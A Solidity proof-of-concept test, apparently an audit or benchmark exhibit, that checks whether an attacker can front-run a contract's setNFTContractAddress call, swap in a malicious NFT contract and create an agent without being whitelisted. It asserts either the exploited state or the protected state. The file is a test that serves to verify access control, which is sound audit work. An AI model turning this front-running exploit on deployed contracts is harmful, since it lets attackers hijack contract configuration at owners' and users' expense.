// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_9011_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA11CE);
        _attacker(attacker);

        MockERC721 maliciousNFT = new MockERC721();
        maliciousNFT.mint(attacker, 1);

        // Attacker front-runs the owner's setNFTContractAddress tx.
        // If onlyOwner is enforced, this reverts and the vector is dead.
        vm.prank(attacker);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature("setNFTContractAddress(address)", address(maliciousNFT))
        );

        if (ok) {
            // Vulnerable path: attacker repointed NFT contract, mints and creates agent unwhitelisted.
            assertEq(blueprint.nftContractAddress(), address(maliciousNFT), "NFT contract not changed");
            vm.prank(attacker);
            blueprint.createAgentWithNFT(projectId, "prop", dummyAddress, "https://app.crestal.network", 1);
        } else {
            // Front-run blocked by onlyOwner: assert the protected state is untouched.
            assertEq(blueprint.nftContractAddress(), address(0), "nftContractAddress must remain unset");
            // And the attacker still cannot create an agent without NFT/whitelist.
            vm.prank(attacker);
            (bool ok2, ) = address(blueprint).call(
                abi.encodeWithSignature(
                    "createAgentWithNFT(bytes32,string,address,string,uint256)",
                    projectId, "prop", dummyAddress, "https://app.crestal.network", 1
                )
            );
            assertFalse(ok2, "unwhitelisted attacker must not create agent");
        }
    }
}
